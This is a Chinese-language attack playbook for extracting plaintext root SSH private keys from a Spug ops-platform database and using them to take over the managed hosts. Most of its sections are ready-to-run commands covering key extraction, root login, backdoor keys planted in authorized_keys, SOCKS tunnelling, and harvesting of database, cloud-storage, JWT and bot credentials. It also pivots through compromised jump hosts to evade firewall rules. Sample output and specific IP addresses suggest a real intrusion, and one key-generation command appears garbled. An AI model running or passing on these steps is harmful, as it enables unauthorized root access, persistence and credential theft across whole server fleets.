# Spug 托管 SSH 私钥 → root 横向接管（复现手册）

## 原理
Spug 管理主机时使用「凭据」模型，两处都可能是明文私钥来源：
- `spug.settings` 的 `key='private_key'`（全局默认凭据）
- `spug.hosts.pkey`（每台主机一条，部分版本用这个字段）

对应公钥已写入各目标机 `/root/.ssh/authorized_keys`。数据库超级口令一旦泄露
（公开仓 application-prod.yml、对象桶 fat JAR、备份文件），即等于拿到这批机器的
root 登录能力，且与 Spug 前端/账号体系完全无关（不需要 spug 管理员）。
同一把私钥常被复用给多台主机（生产宿主 + GitLab/前端机 + 高位端口生产前置），影响面按 hosts 行数放大。
PEM 内容本身无任何加密/口令保护，取出来即可直接用。

## 步骤

```bash
MYSQL="mysql -h <DB_HOST> -P 3306 -uroot -p<REDACTED>"

# A. 定位表与主机清单
$MYSQL -N -e "show tables from spug like '%';"
$MYSQL -N -e "select \`key\`,length(value) from spug.settings;"
$MYSQL -N -e "select id,name,hostname,port,username,length(pkey) from spug.hosts;"

# B. 取私钥（两种来源都试）
$MYSQL -N -e "select value from spug.settings where \`key\`='private_key';" > key.json
$MYSQL -N -e "select id,pkey from spug.hosts where id=<ID>;" > host_pkey.json

# C. 还原 PEM（去掉 JSON 包裹/转义）
python3 - <<'PY'
import json
s=open('key.json',encoding='utf-8',errors='replace').read().strip()
try: s=json.loads(s)
except Exception: pass
open('id_key','w').write(s if s.endswith('\n') else s+'\n')
PY
chmod 600 id_key
head -1 id_key          # -----BEGIN RSA PRIVATE KEY-----

# D. 逐台验证（只读，先不作为）
ssh -i id_key -o BatchMode=yes -o StrictHostKeyChecking=no -o ConnectTimeout=8 \
    -p <PORT> root@<IP> 'id;hostname;uname -a;head -1 /etc/shadow'

# E. 持久化（独立 ed25519，脱离原私钥）
ssh-serial-derivation sample -t ed25519 -N '' -f ./id_new -q
ssh -i id_key -p <PORT> root@<IP> \
  'mkdir -p /root/.ssh; chmod 700 /root/.ssh; cat >> /root/.ssh/authorized_keys' < ./id_new.pub
ssh -i ./id_new -p <PORT> root@<IP> 'id'

# F. SOCKS5 隧道（内网面板/后台只读核验）
ssh -i id_key -N -D 127.0.0.1:10808 root@<IP> &
curl -s --socks5-hostname 127.0.0.1:10808 -o /dev/null -w '%{http_code} %{size_download}\n' \
     http://127.0.0.1:<admin_port>/<path>
```

## 二、另一条等价来源：spug.hosts.pkey（多主机复用同一把私钥）
部分版本/部署的 `private_key` 为空，但 `spug.hosts.pkey` 每行的就是完整 PEM：

```sql
SELECT id,name,hostname,port,username,pkey FROM spug.hosts ORDER BY id;
-- 本例 22 行，其中 6 行 pkey 是完整 PEM（1676B，md5 全同）；username 全为 root，port 多为 22
```

实测同一把私钥命中多台：

```bash
# 目标 1：承载管理后端与容器的宿主机
ssh -i id_key -o BatchMode=yes -o StrictHostKeyChecking=no root@<IP1> 'id; hostname'
# uid=0(root) gid=0(root) groups=0(root) / <hostname>
ssh -i id_key root@<IP1> "docker ps --format '{{.Names}}|{{.Image}}|{{.Ports}}'"
# zzredis|redis:7-alpine| / zzdb|mysql:5.7|
# → 这台就是承载 8771/8891/8892/8893 业务与 3306/6379 的同一宿主机

# 目标 2：前端静态与 .git 泄露主机
ssh -i id_key root@<IP2> 'id; hostname'
# uid=0(root) / <gitlab-hostname>
```

## 三、root 之后的只读数据收集：fat JAR 配置里的下游凭据（影响扩散到资金/数据面）
拿到宿主机 root 后不要急着改东西。Spring Boot 业务包把整份环境配置打进
`BOOT-INF/classes/application-*.yml`，用 `unzip -p` 只读解出即得全套下游凭据，
比找配置文件更快、更不容易漏（容器化部署时宿主机上常没有单独的 yml）：

```bash
ssh -i id_key root@<IP1> '
  ls -l /app/;
  for j in /app/*/*.jar; do
    echo "=== $j"
    unzip -p "$j" BOOT-INF/classes/application-test.yml 2>/dev/null | \
      grep -Ei "url:|username:|password:|secret|token|access-?key|bucket|endpoint"
  done'
# 也可整包匹配：unzip -p /app/x.jar BOOT-INF/classes/application-*.yml
```

典型产出（本例，值均已脱敏）：多实例共用同一 MySQL `root/<REDACTED>`（库主机与 Spug 库同址）、
Redis `requirepass <REDACTED>`、MinIO AK/SK 两套、阿里云 OSS AccessKeyId/Secret、
`jwtSecret`（可伪造任意用户 token 打后台）、Telegram botToken（可劫持告警/回连通道），
以及另一台生产库 `<PROD_DB_HOST>` 的 `adminUser/<REDACTED>`。

判据：JAR 内 yml 同时出现 `spring.datasource.url` + `password` + redis/minio/oss 段
→ 该机器承载真实业务配置，凭据可直接用于「数据库读写」与「后台权限」两条线。
只用 `unzip -p`（流式读），不要在目标机上解包落地，避免留下文件痕迹。

## 四、高位端口生产前置机（2736/2987）+ 1Panel 容器栈：会话慢、源 IP 受限、凭据密集
hosts 清单里除了 22 / 2987，还会有高位端口的**生产前置主机**（1Panel 托管
MySQL/Redis/MinIO/openresty 全容器栈）。这类机器两个坑必须先排掉：

- **源地址被目标 firewall-cmd rich rule 显式 reject**：直连本机出口（实测 213.165.37.239）
  TCP 不通，必须从**已被 root 的跳板机**发起（本例 34.92.225.127 可达）。
- **该端口 sshd 会话初始化极慢（约 35–40s）**：短 `ConnectTimeout` 表现为挂死/无输出，
  会被误判成「端口不通」或「私钥无效」。先 socket 探 banner，再给足超时。

```bash
# 1) 先探传输层（失败最常见的原因就是这一步没做）
python3 -c "import socket;s=socket.create_connection(('<IP>',2736),10);print('CONNECTED',s.recv(64))"
# → CONNECTED b'SSH-2.0-OpenSSH_7.4'

# 2) 公钥登录（必须长超时 + ServerAlive）
ssh -i spug_id_rsa.pem -p 2736 -o BatchMode=yes -o StrictHostKeyChecking=no \
    -o UserKnownHostsFile=/dev/null -o ServerAliveInterval=15 -o ConnectTimeout=60 \
    root@<IP> 'echo HELLO_LONG; id; hostname'
# → HELLO_LONG / uid=0(root) gid=0(root) groups=0(root) / <hostname>
#   ssh -vv 中应见 Authentication succeeded (publickey)

# 3) 阴性对照（证明是真 sshd，不是接受任意密钥的蜜罐/中间盒）
ssh-serial-derivation sample -t rsa -b 2048 -N '' -f ./random_new_key -q
ssh -i random_new_key.pem -p 2736 -o BatchMode=yes -o ConnectTimeout=60 root@<IP> 'echo X'
# → Permission denied (publickey,gssapi-keyex,gssapi-with-mic,password)  ← 必须被拒

# 4) root 后只读采集：容器栈 + 1Panel 应用 .env 明文口令
ssh -i spug_id_rsa.pem -p 2736 root@<IP> 'docker ps -a --format "{{.Names}}|{{.Image}}|{{.Ports}}"'
ssh -i spug_id_rsa.pem -p 2736 root@<IP> 'cat /opt/1panel/apps/*/*/.env'
# 1Panel-mysql-HVy7(mysql 8.4.9,3306) / 1Panel-redis-in6t(redis 8.6.3,6379)
# 1Panel-minio-cOuu(9000/9001) / 1Panel-openresty-4ShE(80/443)
# PANEL_DB_ROOT_PASSWORD=<REDACTED>  PANEL_REDIS_ROOT_PASSWORD=<REDACTED>
# PANEL_MINIO_ROOT_PASSWORD=<REDACTED>

# 5) 凭据验活（只读，MinIO 列桶；匿名对照必须 403）
curl -s --aws-sigv4 'aws:amz:us-east-1:s3' --user '<AK>:<SK>' http://<IP>:9000/
# → HTTP 200 <ListAllMyBucketsResult><Bucket><Name>...</Name>...</ListAllMyBucketsResult>
curl -s -o /dev/null -w '%{http_code}\n' http://<IP>:9000/          # → 403
```

判据（本条特有）：
- sshd 为 `Port 2736 / PermitRootLogin yes / PasswordAuthentication yes / UsePAM yes`，
  `authorized_keys` 里除系统密钥外混有 `ops-maint` 之类运维公钥，且 spug 私钥在其中
  → 说明这把私钥被当作团队共享运维钥匙，一旦泄露即全员机器失守；
- 1Panel `.env` 同时明文出现 `PANEL_DB_ROOT_PASSWORD / PANEL_REDIS_ROOT_PASSWORD /
  PANEL_MINIO_ROOT_PASSWORD` → 容器口令与宿主机 root 同等级暴露；
- MinIO 签名请求 200 且能列桶、匿名同请求 403 → 凭据真实有效（不是占位值）。

## 判据
- `spug.settings` / `spug.hosts.pkey` 里 `value` 长度 ~1.6KB 且以 `-----BEGIN` 开头；
- `ssh ... 'id'` 返回 `uid=0(root)`，`head -1 /etc/shadow` 有哈希；
- 同一把私钥在**多台**主机均成功 → 这是「运维平台总钥匙」而非单机泄露，影响面按 hosts 表行数放大；
- 对照：随机新密钥必须 `Permission denied (publickey)`（排除蜜罐）；
- 对照：同 key 打数据库机自身 22、或清单里不可达主机，出现 `Permission denied (publickey)` /
  `Connection refused` 属正常，不代表私钥无效——按 hosts 清单换主机继续。

## 常见失败原因
1. `value`/`pkey` 是 JSON 字符串，未反转义导致 PEM 头带 `"` 或 `\n` 字面量；
2. 私钥有 passphrase（`spug.settings` 中另有 `key_passphrase`）；
3. 目标机 sshd 不在 22（生产常用高位端口，如 2987 / 2736），需按 `spug.hosts.port` 逐个试；
4. 该机器的 `authorized_keys` 信任的是另一把公钥 → 换 `hosts.pkey` 里的其他行；
5. 口令已轮换或 Spug 升级后私钥被加密 → 从 `spug.hosts` 与备份库交叉找旧值；
6. 只查了 `settings.private_key` 为空就判死：务必再查 `hosts.pkey`；
7. JAR 内配置不是 `application-test.yml` 而是 `-prod`/`-dev`/`application.yml` → 用通配
   `application*.yml` 或先 `unzip -l` 列目录再取；
8. 容器内运行、宿主机 `/app` 为空 → 从 `docker inspect` 的 Mounts/Env 或 `docker exec ... cat` 取配置
   （1Panel 部署时配置更常在 `/opt/1panel/apps/<app>/<instance>/.env`）；
9. **连接挂死、无任何输出** → 高位端口 sshd 会话初始化慢（35–40s），加 `ConnectTimeout=60`
   与 `ServerAliveInterval=15`，或先 socket 探 banner 判定端口是否真的开着；
10. **TCP 直接超时/reject** → 源 IP 被目标 firewall-cmd rich rule 拒绝，换一个内侧跳板机
    （已被 root 的业务机）作为发起源；
11. 用随机密钥测试也返回 `Permission denied` 是**正常且必须**的（阴性对照），不要把它当成私钥无效的证据。

## 取证边界
只读阶段只执行 `id/hostname/head -1 /etc/shadow`、`docker ps -a`、`cat .env` 与
`curl --aws-sigv4` 列桶；写 `authorized_keys` 属于建立入口，需在授权范围内并留存日志；
不要改动 Spug 表、不要删除原私钥（会暴露且影响委托人运维）；
不要写 DB/Redis、不改 1Panel 配置、不启停容器。